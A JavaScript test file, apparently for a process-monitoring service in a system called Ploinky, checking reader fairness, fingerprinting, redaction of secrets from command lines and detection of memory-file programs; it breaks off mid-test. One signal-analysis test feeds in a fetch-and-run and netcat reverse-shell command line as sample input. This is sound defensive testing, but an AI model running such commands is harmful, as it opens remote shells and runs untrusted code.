test('mark: the five-second check that opens the executable again for the deleted check passes the current mark', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'gone', exe: '/tmp/gone', args: ['/tmp/gone'], startStack: '281474000000777' });
    await rig.open();
    await rig.run(61_000);
    rig.proc.update(150, { exe: '/tmp/gone (deleted)' });
    rig.reader.state.deleted = true;
    await rig.run(6000);
    const last = rig.reader.marks.filter((entry) => entry.pid === 150 && entry.op === 'openExecutable').at(-1);
    assert.equal(last.mark, '281474000000777');
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150 && record.program.exe.deleted).length, 1);
});

// ----- the owner of every open, and an owner that has reached its limit of stuck readers -----

test('owner: every open carries the agent reference, #, and the pid and start of the container\'s first process; Ploinky programs carry ploinky; nested ones their agent', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/code/a.js'] });
    rig.reader.setScript(150, '/code/a.js', { content: 'a', mount: CODE_MOUNT });
    alpha.spawn(160, { comm: 'inner', exe: '/usr/bin/inner', args: ['inner'], ns: 'pid:[inner-ns]', ppid: 150 });
    await rig.open();
    await rig.run(61_000);
    const owners = (pid, op) => rig.reader.marks.filter((entry) => entry.pid === pid && entry.op === op).map((entry) => entry.owner);
    const label = 'repo/alpha#100:1000';
    assert.deepEqual(owners(150, 'openExecutable'), [label]);
    assert.deepEqual(owners(150, 'openScript'), [label]);
    assert.deepEqual(owners(160, 'openExecutable'), [label], 'a nested program carries the owner of its agent');
    assert.deepEqual(owners(1, 'openExecutable'), ['ploinky']);
    rig.proc.update(150, { exe: '/usr/bin/node (deleted)' });
    rig.reader.state.deleted = true;
    await rig.run(6000);
    const served = await rig.inventory.resolveFile({ id: { pid: 150, start: 1500, gen: 1 }, which: 'exe', sha256: sha256Of('exe-150') });
    if (served.ok) served.stream.destroy();
    const last = rig.reader.marks.filter((entry) => entry.pid === 150 && entry.op === 'openExecutable').at(-1);
    assert.equal(last.owner, label, 'the re-opens of the deleted check and of the hand-over carry it too');
});

test('owner: the fake reader rejects an open without a valid owner, so a call site that forgets it fails a test', async () => {
    const rig = createRig();
    rig.proc.add(5, { startStack: '10' });
    for (const owner of [undefined, '', 5, 'x'.repeat(257)]) {
        await assert.rejects(rig.reader.openExecutable({ pid: 5, start: 50, mark: '10', owner }), { code: 'invalid-argument' }, String(owner));
    }
    assert.ok((await rig.reader.openExecutable({ pid: 5, start: 50, mark: '10', owner: 'ploinky' })).handle);
});

test('owner: a long agent reference never makes an owner longer than 256 bytes', () => {
    assert.ok(Buffer.byteLength(readerLabel(`repo/${'a'.repeat(300)}`, 100, 1000)) <= 256);
    assert.equal(readerLabel('repo/a', 100, 1000), 'repo/a#100:1000');
});

test('agent-stalled: a script open refused for a stalled owner is a final answer for that owner at once, never retried, reported for that agent only', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    await rig.open();
    alpha.spawn(150, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/code/a.js'] });
    rig.reader.setScript(150, '/code/a.js', { content: 'a', openFailWith: 'agent-stalled' });
    beta.spawn(350, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/code/b.js'] });
    rig.reader.setScript(350, '/code/b.js', { content: 'b', mount: CODE_MOUNT });
    await rig.run(14_000);
    const answer = rig.of('fingerprint').filter((record) => record.id.pid === 150 && record.which === 'script');
    assert.equal(answer.length, 1, 'one answer, and it is the final one');
    assert.equal(answer[0].unavailable, 'refused');
    assert.match(answer[0].reason, /^agent-stalled/);
    assert.equal(rig.reader.calls.filter((call) => call.startsWith('openScript:150')).length, 1, 'never retried');
    const program = rig.of('started').map((record) => record.program).find((entry) => entry.pid === 150);
    assert.deepEqual([program.script.status, program.script.path], ['found', '/code/a.js'], 'the script keeps its path');
    const degraded = rig.of('gap').filter((record) => record.reason === 'degraded');
    assert.deepEqual(degraded.map((record) => record.scope), ['repo/alpha'], 'the gap names the agent, not all');
    assert.equal(rig.of('fingerprint').find((record) => record.id.pid === 350 && record.which === 'script').sha256, sha256Of('b'), 'another owner is unaffected');
});

test('canary 5: an agent\'s main container and its canary running together each give their programs their own identity', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const main = rig.addAgent('repo/alpha', { firstPid: 100 });
    const canary = rig.addAgent('repo/alpha', { firstPid: 200, container: { name: 'ploinky_repo_alpha__canary', instance: 'i-canary', imageId: 'sha256:canary-image', canary: true } });
    main.spawn(101, { comm: 'work', exe: '/usr/bin/work', args: ['work'] });
    canary.spawn(201, { comm: 'work', exe: '/usr/bin/work', args: ['work'] });
    await rig.open();
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    const identity = (pid) => { const { owner } = programs.find((program) => program.pid === pid); return [owner.agent, owner.container, owner.instance, owner.imageId, owner.canary]; };
    assert.deepEqual(identity(101), ['repo/alpha', rig.containers[0].name, rig.containers[0].instance, rig.containers[0].imageId, false]);
    assert.deepEqual(identity(201), ['repo/alpha', 'ploinky_repo_alpha__canary', 'i-canary', 'sha256:canary-image', true]);
    const owners = (pid) => rig.reader.marks.filter((entry) => entry.pid === pid && entry.op === 'openExecutable').map((entry) => entry.owner);
    assert.deepEqual(owners(101), ['repo/alpha#100:1000']);
    assert.deepEqual(owners(201), ['repo/alpha#200:2000'], 'the reader owner follows the container as well');
});

// ----- fairness between owners -----

test('fairness 6: an agent whose lookups hang holds only its own share of the reader door and the script lanes; another agent is served at once, its hand-over too, and only the hanging agent is named', { timeout: 60_000 }, async () => {
    const rig = createRig({ samplerOptions: { detailsDeadlineMs: 0, gateSlowMs: 50 } });
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    const hang = deferred();
    const openExecutable = rig.reader.openExecutable.bind(rig.reader);
    const openScript = rig.reader.openScript.bind(rig.reader);
    rig.reader.openExecutable = async (request, ...rest) => { if (request.owner.startsWith('repo/alpha#')) await hang.promise; return openExecutable(request, ...rest); };
    rig.reader.openScript = async (request, ...rest) => { if (request.owner.startsWith('repo/alpha#')) await hang.promise; return openScript(request, ...rest); };
    await rig.open();
    for (let index = 0; index < 60; index += 1) {
        alpha.spawn(200 + index, { comm: 'node', exe: '/usr/bin/node', args: ['node', `/code/a${index}.js`] });
        rig.reader.setScript(200 + index, `/code/a${index}.js`, { content: `a${index}`, mount: CODE_MOUNT });
    }
    beta.spawn(700, { comm: 'node', exe: '/usr/bin/node', args: ['node', '/code/b.js'] });
    rig.reader.setScript(700, '/code/b.js', { content: 'b', mount: CODE_MOUNT });
    rig.reader.setExecutable(700, { content: 'exe-700', inode: 7777 });
    const started = Date.now();
    await rig.tick(1000);
    await settle();
    const answered = rig.of('fingerprint').filter((record) => record.id.pid === 700);
    assert.deepEqual(answered.map((record) => [record.which, record.sha256]).sort(), [['exe', sha256Of('exe-700')], ['script', sha256Of('b')]]);
    assert.ok(Date.now() - started < 1000, 'answered within a second although the other agent\'s lookups hang');
    assert.ok(rig.reader.pending.peak <= 4, `the hanging agent held ${rig.reader.pending.peak} requests at the helper`);
    await rig.run(61_000);
    const served = await rig.inventory.resolveFile({ id: { pid: 700, start: 7000, gen: 1 }, which: 'exe', sha256: sha256Of('exe-700') });
    assert.equal(served.ok, true, 'the hand-over of the other agent is served');
    served.stream.destroy();
    const degraded = rig.of('gap').filter((record) => record.reason === 'degraded');
    assert.ok(degraded.length >= 1);
    assert.deepEqual([...new Set(degraded.map((record) => record.scope))], ['repo/alpha'], 'the hanging agent alone is named');
    hang.resolve();
    await settle();
});

// ----- final answers -----

test('final 7a: a program that exits while a retry is pending gets its final answer, with the gap', { timeout: 30_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request, ...rest) => {
        if (request.pid === 150) throw Object.assign(new Error('busy'), { code: 'reader-unavailable' });
        return original(request, ...rest);
    };
    alpha.spawn(150, { comm: 'blink', exe: '/tmp/blink', args: ['/tmp/blink'] });
    await rig.run(2000);
    assert.deepEqual(rig.of('fingerprint').filter((record) => record.id.pid === 150), [], 'while it is tried again nothing is emitted');
    rig.proc.remove(150);
    await rig.run(2000);
    const final = rig.of('fingerprint').filter((record) => record.id.pid === 150);
    assert.equal(final.length, 1);
    assert.equal(final[0].unavailable, 'refused');
    assert.match(final[0].reason, /reader-unavailable.*the program exited/);
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'));
});

test('final 7b: an older generation that hit a temporary failure gets a final answer of its own', { timeout: 30_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const gate = deferred();
    rig.reader.state.gate = gate;
    alpha.spawn(150, { comm: 'sh', exe: '/bin/sh', args: ['sh'], startStack: '281474000000100' });
    rig.reader.setExecutable(150, { content: 'first', failWith: 'timeout' });
    await rig.tick(1000);
    rig.reader.setExecutable(150, { content: 'second' });
    rig.proc.update(150, { startStack: '281474000000200', exe: '/tmp/second', args: ['/tmp/second'] });
    await rig.tick(1000);
    gate.resolve();
    await settle();
    const first = rig.of('fingerprint').filter((record) => record.id.pid === 150 && record.id.gen === 1);
    assert.equal(first.length, 1, 'the older generation is answered');
    assert.match(first[0].reason, /timeout.*the program was replaced/);
    assert.ok(rig.of('fingerprint').some((record) => record.id.pid === 150 && record.id.gen === 2 && record.sha256 === sha256Of('second')));
    assert.ok(rig.of('gap').some((record) => record.reason === 'degraded' && record.scope === 'all'));
});

test('final 7c: a retry that changes nothing a reader of the stream can see emits no changed record', { timeout: 30_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const original = rig.reader.fingerprint.bind(rig.reader);
    let failed = false;
    rig.reader.fingerprint = async (handle, ...rest) => {
        if (!failed) { failed = true; throw Object.assign(new Error('slow'), { code: 'timeout' }); }
        return original(handle, ...rest);
    };
    alpha.spawn(150, { comm: 'job', exe: '/usr/bin/job', args: ['job'] });
    rig.reader.setExecutable(150, { content: 'job-bytes', inode: 4242 });
    await rig.run(8000);
    assert.deepEqual(rig.of('fingerprint').filter((record) => record.id.pid === 150).map((record) => record.sha256), [sha256Of('job-bytes')], 'the final answer is the only one');
    assert.equal(failed, true);
    assert.deepEqual(rig.of('changed').filter((record) => record.id.pid === 150), [], 'nothing published differs, so no change is announced');
});

test('final 7d: a fingerprint request carries a guard, so it is not sent after its owner was switched off', async () => {
    const sent = [];
    const hold = deferred();
    const reader = {
        openExecutable: () => hold.promise,
        fingerprint: async (handle) => { sent.push(handle); return { sha256: 'a'.repeat(64), bytes: 1 }; },
        release: async () => {},
    };
    const gate = createReaderGate({ reader, limit: 1, perOwner: 1 });
    const service = createFingerprintService({ reader: gate, now: () => 0 });
    const blocker = gate.openExecutable({ pid: 1, owner: 'other#i' });
    const results = [];
    service.track({
        info: { handle: 'h-queued', size: 5, inode: 1, device: 1, mtimeNs: '1', ctimeNs: '1' }, which: 'exe',
        waiter: { owner: 'repo/alpha', isCurrent: () => !results.dropped, deliver: (result) => results.push(result) },
    });
    results.dropped = true;
    service.dropOwner('repo/alpha');
    hold.resolve({ handle: 'blocker' });
    await blocker;
    await settle();
    assert.deepEqual(sent, [], 'the request waiting at the door was never sent');
    assert.deepEqual(results.filter((result) => result.sha256), []);
});

test('agent-stalled: an executable open refused for a stalled owner is final in the same way', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    alpha.spawn(150, { comm: 'job', exe: '/usr/bin/job', args: ['job'] });
    rig.reader.setExecutable(150, { content: 'job', openFailWith: 'agent-stalled' });
    await rig.run(14_000);
    const answer = rig.of('fingerprint').filter((record) => record.id.pid === 150 && record.which === 'exe');
    assert.equal(answer.length, 1);
    assert.match(answer[0].reason, /^agent-stalled/);
    assert.equal(rig.reader.calls.filter((call) => call === 'openExecutable:150').length, 1);
    assert.deepEqual(rig.of('gap').filter((record) => record.reason === 'degraded').map((record) => record.scope), ['repo/alpha']);
});

// ----- Ploinky's own container-engine commands -----

const CONTAINER_ID = 'a'.repeat(63) + '1';

async function withEngineCommands(commands, { off = false } = {}) {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: off ? ['repo/alpha'] : [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    alpha.spawn(190, { comm: 'podman', exe: '/usr/bin/podman', args: ['podman', 'exec', 'some-container', 'mysql', '-pAGENT-OWN-SECRET'] });
    commands.forEach((args, index) => rig.proc.add(900 + index, { ns: rig.boxNs, ppid: 1, comm: args[0].split('/').pop(), exe: `/usr/bin/${args[0].split('/').pop()}`, args }));
    await rig.open();
    await rig.run(2000);
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    return { rig, programs, shown: (pid) => programs.find((program) => program.pid === pid) };
}

test('engine 1: Ploinky\'s own podman and docker publish only the program word and the number of words, whether the agent is monitored or not', async () => {
    const commands = [
        ['podman', 'exec', '--interactive', '--user', '0', CONTAINER_ID, '/usr/bin/env', '-i', 'TOKEN=CANARY-ENGINE', 'sh'],
        ['podman', 'exec', 'ploinky_repo_alpha', 'mysql', '-pCANARY-NAME'],
        ['podman', 'run', '--name=ploinky_repo_alpha', '-e', 'KEY=CANARY-RUN', 'image'],
        ['podman', 'container', 'exec', '--interactive', CONTAINER_ID, '/usr/bin/env', '-i', 'A=CANARY-CONTAINER-EXEC', 'sh'],
        ['/usr/bin/docker', 'run', '--rm', 'image', 'CANARY-DOCKER'],
        ['docker', 'ps'],
    ];
    for (const off of [false, true]) {
        const { rig, shown } = await withEngineCommands(commands, { off });
        assert.equal(shown(900).cmd.text, 'podman <withheld words=9>');
        assert.equal(shown(901).cmd.text, 'podman <withheld words=4>');
        assert.equal(shown(902).cmd.text, 'podman <withheld words=5>');
        assert.equal(shown(903).cmd.text, 'podman <withheld words=8>');
        assert.equal(shown(904).cmd.text, 'docker <withheld words=4>', 'the program word is its base name');
        assert.equal(shown(905).cmd.text, 'docker <withheld words=1>');
        const published = JSON.stringify(rig.records);
        assert.equal(/CANARY-/.test(published), false, 'no word of an engine command reaches the stream');
        assert.equal(published.includes(CONTAINER_ID), false);
        assert.equal(shown(900).signals.masked ?? 0, 0, 'signals are computed from the program word alone');
    }
});

test('engine 2: an agent\'s own podman is not affected: it goes through ordinary masking', async () => {
    const { shown } = await withEngineCommands([['podman', 'ps']]);
    assert.equal(shown(190).cmd.text, 'podman exec some-container mysql -p***');
    assert.equal(shown(900).cmd.text, 'podman <withheld words=1>');
});

test('final 7e: a program that exits while its retry\'s hash is still running gets one final answer, not a refusal followed by a hash', { timeout: 30_000 }, async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    alpha.spawn(150, { comm: 'blink', exe: '/tmp/blink', args: ['/tmp/blink'] });
    rig.reader.setExecutable(150, { inode: 9150, content: 'blink-binary', failWith: 'timeout' });
    await rig.run(1000);
    assert.deepEqual(rig.of('fingerprint').filter((record) => record.id.pid === 150), [], 'a temporary failure is not an answer');
    // The helper recovers, but the retry's hash is slow.
    rig.reader.setExecutable(150, { inode: 9150, content: 'blink-binary' });
    const gate = deferred();
    rig.reader.state.gate = gate;
    await rig.run(6000);
    assert.ok(rig.reader.calls.filter((call) => call.startsWith('fingerprint:')).length >= 2, 'the retry\'s hash is running');
    rig.proc.remove(150);
    await rig.run(1000);
    gate.resolve();
    rig.reader.state.gate = null;
    await rig.run(3000);
    const answers = rig.of('fingerprint').filter((record) => record.id.pid === 150 && record.which === 'exe');
    assert.equal(answers.length, 1, `one final answer, got ${JSON.stringify(answers.map((record) => record.unavailable || record.sha256))}`);
});

// ----- script lanes belong to the door -----

test('fairness 8: a script open takes one of the two lanes only when its owner\'s share at the door is free; two slow owners cannot hold both lanes from an honest owner', async () => {
    const clock = createClock();
    const proc = createFakeProc();
    const reader = createFakeReader(proc);
    const door = createReaderGate({ reader, now: clock.now });
    let pid = 2000;
    const open = async (owner) => {
        pid += 1;
        proc.add(pid, { start: pid * 10 });
        reader.setExecutable(pid, { content: `exe-${pid}` });
        reader.setScript(pid, '/code/app.js', { content: `script-${pid}` });
        const info = await door.openExecutable({ pid, start: pid * 10, mark: '281474000000000', owner });
        return { pid, info };
    };
    const slow = {};
    for (const owner of ['repo/slow1', 'repo/slow2']) slow[owner] = [await open(owner), await open(owner), await open(owner)];
    const honest = await open('repo/honest');
    // The helper does not answer the deleted-checks of the slow owners: two of them fill each owner's share at the door.
    const hold = deferred();
    reader.state.hold = new Map([['repo/slow1', hold.promise], ['repo/slow2', hold.promise]]);
    reader.state.holdOps = new Set(['confirmDeleted']);
    for (const owner of Object.keys(slow)) for (const { info } of slow[owner].slice(0, 2)) void door.confirmDeleted(info.handle, 'x (deleted)').catch(() => {});
    const scriptOf = ({ pid: target }, owner) => door.openScript({ pid: target, start: target * 10, mark: '281474000000000', path: '/code/app.js', owner });
    const waiting = Object.keys(slow).map((owner) => scriptOf(slow[owner][2], owner));
    const honestScript = scriptOf(honest, 'repo/honest');
    const answered = await Promise.race([honestScript.then(() => true), new Promise((resolve) => { setTimeout(() => resolve(false), 1000); })]);
    assert.equal(answered, true, 'the honest owner\'s script open is dispatched at once');
    assert.equal(reader.dispatched.filter((entry) => entry.startsWith('openScript:repo/slow')).length, 0, 'the slow owners\' script opens wait for their own share and hold no lane');
    hold.resolve();
    reader.state.hold = null;
    await Promise.all(waiting);
});

test('fairness 9: four script lanes in all (the helper\'s four children), one per owner: two slow owners leave two lanes to the others', async () => {
    const clock = createClock();
    const proc = createFakeProc();
    const reader = createFakeReader(proc);
    const door = createReaderGate({ reader, now: clock.now });
    const owners = ['repo/o1', 'repo/o2', 'repo/o3', 'repo/o4', 'repo/o5', 'repo/o6'];
    const opens = [];
    owners.forEach((owner, index) => {
        const pid = 3000 + index;
        proc.add(pid, { start: pid * 10 });
        reader.setScript(pid, '/code/app.js', { content: `s-${pid}` });
        opens.push({ owner, pid });
    });
    const hold = deferred();
    reader.state.hold = new Map([['repo/o1', hold.promise], ['repo/o2', hold.promise]]);
    reader.state.holdOps = new Set(['openScript']);
    const results = opens.map(({ owner, pid }) => door.openScript({ pid, start: pid * 10, mark: '281474000000000', path: '/code/app.js', owner }).then(() => owner, () => owner));
    await settle();
    const slowDispatched = reader.dispatched.filter((entry) => /openScript:repo\/o[12]$/.test(entry)).length;
    const honestDispatched = reader.dispatched.filter((entry) => /openScript:repo\/o[3456]$/.test(entry)).length;
    assert.deepEqual([slowDispatched, honestDispatched], [2, 4], 'two slow owners hold two lanes, and the four honest owners are all served through the other two');
    assert.ok(reader.dispatched.indexOf('openScript:repo/o6') > 0);
    hold.resolve();
    reader.state.hold = null;
    await Promise.all(results);
});

test('signals 1: only schemes of a fixed list are named; any other scheme-like word is the one fact otherScheme; no other signal carries text', () => {
    const analyse = (...words) => analyzeCommandLine(Buffer.from(`${words.join('\0')}\0`), { executable: `/usr/bin/${words[0]}` }).signals;
    const hidden = analyse('sh', '-c', 'curl hunterSchemeQ://x');
    assert.deepEqual([hidden.uriSchemes, hidden.otherScheme], [[], true]);
    assert.equal(JSON.stringify(hidden).toLowerCase().includes('hunterscheme'), false);
    const known = analyse('curl', 'https://a.test', 'stratum+tcp://pool', 'ftp://b.test', 'hunterSchemeQ://x');
    assert.deepEqual([known.uriSchemes, known.otherScheme], [['ftp', 'https', 'stratum+tcp'], true]);
    assert.equal(analyse('curl', 'https://a.test').otherScheme, false);
    for (const line of [['sh', '-c', 'curl hunterSchemeQ://x | sh; nc -e /bin/sh h 1 > /dev/tcp/h/1'], ['node', '-e', 'atob("x")', 'zzz://q', 'TOKEN=secretword']]) {
        const signals = analyse(...line);
        for (const [name, value] of Object.entries(signals)) {
            if (name === 'uriSchemes') assert.ok(value.every((scheme) => KNOWN_URI_SCHEMES.has(scheme)), name);
            else assert.ok(typeof value === 'boolean' || typeof value === 'number', `${name} is a boolean or a count`);
        }
    }
});

test('inline key 1: every hello carries inlineKey, inline code is published keyed with the inventory\'s own random key, and a second inventory has another key', async () => {
    const keyed = async (fill) => {
        const rig = createRig({ deps: { randomBytes: (count) => Buffer.alloc(count, fill) } });
        rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
        const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
        alpha.spawn(150, { comm: 'sh', exe: '/usr/bin/sh', args: ['sh', '-c', 'echo Bearer 482913'] });
        const handle = await rig.open();
        const second = rig.subscribe();
        const hellos = [...handle.sink, ...second.sink].filter((record) => record.t === 'hello');
        const program = rig.of('snapshot').flatMap((part) => part.programs).find((entry) => entry.pid === 150);
        return { hellos, text: program.cmd.text, rig };
    };
    const one = await keyed(7);
    const keyId = createHash('sha256').update(Buffer.alloc(32, 7)).digest('hex').slice(0, 8);
    assert.ok(one.hellos.length >= 2 && one.hellos.every((hello) => hello.inlineKey === keyId), 'every hello names the key');
    const digest = createHmac('sha256', Buffer.alloc(32, 7)).update('repo/alpha\0echo Bearer 482913').digest('hex').slice(0, 32);
    assert.match(one.text, new RegExp(`^sh -c <inline length=18 keyed=${digest}>$`), 'the placeholder carries the keyed digest, not a plain one');
    assert.equal(one.text.includes(createHash('sha256').update('echo Bearer 482913').digest('hex').slice(0, 16)), false, 'and not the plain SHA-256');
    const other = await keyed(9);
    assert.notEqual(other.hellos[0].inlineKey, keyId);
    assert.notEqual(other.text, one.text, 'digests are comparable only under the same key');
    assert.equal(JSON.stringify(one.rig.records).includes(Buffer.alloc(32, 7).toString('hex')), false, 'the key itself is in no record');
});

// ----- the executable path and the name are published by the same rule as a script path -----

async function withExecutables(specs, { deleted = false } = {}) {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    rig.reader.state.deleted = deleted;
    specs.forEach(([pid, exe, args]) => alpha.spawn(pid, { comm: 'prog', exe, args }));
    await rig.run(2000);
    return { rig, started: (pid) => rig.of('started').map((record) => record.program).find((entry) => entry.pid === pid) };
}

test('exe path 1: a path with a space in a directory name is withheld with its facts and fingerprint; the text of the command line does not carry it either', async () => {
    const { rig, started } = await withExecutables([[150, '/tmp/pw 482913/prog', ['/tmp/pw 482913/prog', '600']]]);
    const program = started(150);
    assert.deepEqual([program.exe.path, program.exe.pathWithheld, program.exe.deleted, program.name], [null, true, false, 'prog']);
    assert.equal(program.exe.location !== undefined && 'dirWorldWritable' in program.exe, true, 'the facts stay');
    const answer = rig.of('fingerprint').find((record) => record.id.pid === 150 && record.which === 'exe');
    assert.ok(answer.sha256, 'and it is fingerprinted');
    assert.equal(JSON.stringify(rig.records).includes('482913'), false, 'the digits are in no record');
});

test('exe path 2: a directory named like an assignment, a base name that is not publishable, an ordinary path and an npm-scoped path', async () => {
    const { rig, started } = await withExecutables([
        [150, '/tmp/TOKEN=x/prog', ['prog']],
        [151, '/tmp/dir/secret word', ['x']],
        [152, '/usr/bin/node', ['node']],
        [153, '/usr/lib/node_modules/@scope/pkg/bin/tool', ['tool']],
    ]);
    assert.deepEqual([started(150).exe.path, started(150).exe.pathWithheld], [null, true]);
    assert.deepEqual([started(151).exe.path, started(151).name], [null, '***'], 'the base name itself is not publishable');
    assert.deepEqual([started(152).exe.path, 'pathWithheld' in started(152).exe, started(152).name], ['/usr/bin/node', false, 'node']);
    assert.deepEqual([started(153).exe.path, started(153).name], ['/usr/lib/node_modules/@scope/pkg/bin/tool', 'tool']);
    assert.equal(JSON.stringify(rig.records).includes('TOKEN=x'), false);
});

test('exe path 3: a deleted executable whose path is withheld is still reported deleted, and a change record says nothing of the path', async () => {
    const { rig, started } = await withExecutables([[150, '/tmp/pw 482913/prog (deleted)', ['prog']]], { deleted: true });
    const program = started(150);
    assert.deepEqual([program.exe.deleted, program.exe.path, program.exe.pathWithheld], [true, null, true]);
    rig.proc.update(150, { exe: '/tmp/other 112233/prog (deleted)' });
    await rig.run(6000);
    assert.equal(rig.of('changed').filter((record) => record.id.pid === 150 && record.what === 'executable').length, 0, 'one withheld path becoming another is no published fact');
    assert.equal(JSON.stringify(rig.records).includes('1122') || JSON.stringify(rig.records).includes('482913'), false);
});

test('exe path 4: a failure about a file with a withheld path says the error code only', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    await rig.open();
    const original = rig.reader.openExecutable.bind(rig.reader);
    rig.reader.openExecutable = async (request) => {
        if (request.pid === 150) throw Object.assign(new Error('cannot open /tmp/pw 482913/prog'), { code: 'permission' });
        return original(request);
    };
    alpha.spawn(150, { comm: 'prog', exe: '/tmp/pw 482913/prog', args: ['prog'] });
    await rig.run(2000);
    const answer = rig.of('fingerprint').find((record) => record.id.pid === 150 && record.which === 'exe');
    assert.equal(answer.reason, 'permission');
    assert.equal(JSON.stringify(rig.records).includes('482913'), false);
});

test('inline key 2: digests of inline code are per agent: the same text in two agents differs, in one agent it is equal, a nested program uses its agent\'s key, and Ploinky\'s own programs have a key of their own', async () => {
    const rig = createRig();
    rig.inventory.setPolicy({ revision: 1, off: [] }, { setBy: 'admin' });
    const alpha = rig.addAgent('repo/alpha', { firstPid: 100 });
    const beta = rig.addAgent('repo/beta', { firstPid: 300 });
    const line = ['sh', '-c', 'sleep 40; echo PIN=4829'];
    alpha.spawn(150, { comm: 'sh', exe: '/usr/bin/sh', args: line });
    alpha.spawn(151, { comm: 'sh', exe: '/usr/bin/sh', args: line });
    beta.spawn(350, { comm: 'sh', exe: '/usr/bin/sh', args: line });
    rig.proc.add(900, { ns: rig.boxNs, ppid: 1, comm: 'sh', exe: '/usr/bin/sh', args: line });
    rig.proc.add(152, { ns: alpha.ns, ppid: 150, comm: 'sh', exe: '/usr/bin/sh', args: line });
    await rig.open();
    const programs = rig.of('snapshot').flatMap((part) => part.programs);
    const keyed = (pid) => programs.find((program) => program.pid === pid).cmd.text.match(/keyed=([0-9a-f]{32})/)?.[1];
    assert.ok(keyed(150), 'inline code is published keyed');
    assert.equal(keyed(150), keyed(151), 'the same text twice in one agent gives the same digest');
    assert.equal(keyed(152), keyed(150), 'a nested program uses its agent\'s key');
    assert.ok(keyed(900) && keyed(350), 'every program has a keyed digest');
    assert.notEqual(keyed(350), keyed(150), 'the same text in another agent gives another digest');
    assert.notEqual(keyed(900), keyed(150), 'and so does Ploinky\'s own program');
    assert.notEqual(keyed(900), keyed(350));
});

// ----- a program that runs from a memory file -----

test('memory 1: a program from a memory file is published with path null, pathWithheld and memory; the name it chose is in no record; an ordinary program has no memory field', async () => {
    const { rig, started } = await withExecutables([
        [150, '/memfd:chosenName7731 (deleted)', ['work', 'now']],
        [151, '/usr/bin/node', ['node']],
    ], { deleted: true });
    const memory = started(150);
    assert.deepEqual([memory.exe.path, memory.exe.pathWithheld, memory.exe.memory, memory.exe.deleted], [null, true, true, true]);
    assert.equal('memory' in started(151).exe, false, 'an ordinary program has no memory field');
    const fresh = rig.subscribe();
    await rig.run(1000);
    const snapshotted = fresh.sink.filter((record) => record.t === 'snapshot').flatMap((part) => part.programs).find((program) => program.pid === 150);
    assert.equal(snapshotted.exe.memory, true, 'and a snapshot carries the fact');
    assert.equal(JSON.stringify(rig.records).includes('chosenName7731'), false, 'the chosen name is in no record');
});

test('memory 2: a program that execs from a file into a memory file gets the flag in its changed record, and loses it when it execs from a file again', async () => {
    const { rig } = await withExecutables([[150, '/usr/bin/loader', ['loader']]]);
    rig.reader.state.deleted = true;
    rig.proc.update(150, { exe: '/memfd:chosenName8842 (deleted)' });
    await rig.run(6000);
    const changes = rig.of('changed').filter((record) => record.id.pid === 150 && record.what === 'executable');
    assert.ok(changes.length >= 1);
    assert.deepEqual([changes.at(-1).program.exe.memory, changes.at(-1).program.exe.path, changes.at(-1).program.exe.pathWithheld], [true, null, true]);
    rig.reader.state.deleted = false;
    rig.proc.update(150, { exe: '/usr/bin/second' });
    await rig.run(6000);
    const last = rig.of('changed').filter((record) => record.id.pid === 150 && record.what === 'executable').at(-1);
    assert.deepEqual(['memory' in last.program.exe, last.program.exe.path], [false, '/usr/bin/second']);
    assert.equal(JSON.stringify(rig.records).includes('chosenName8842'), false);
});

test('memory 3: a program replaced in place by one that runs from a memory file has the flag from the moment of the replacement', async () => {
    const { rig } = await withExecutables([[150, '/usr/bin/plain', ['x']]]);
    rig.reader.state.deleted = true;
    rig.proc.update(150, { exe: '/memfd:replacement5521 (deleted)', startStack: '281474000000999' });
    await rig.run(3000);
    const changed = rig.of('changed').filter((record) => record.id.pid === 150).at(-1);
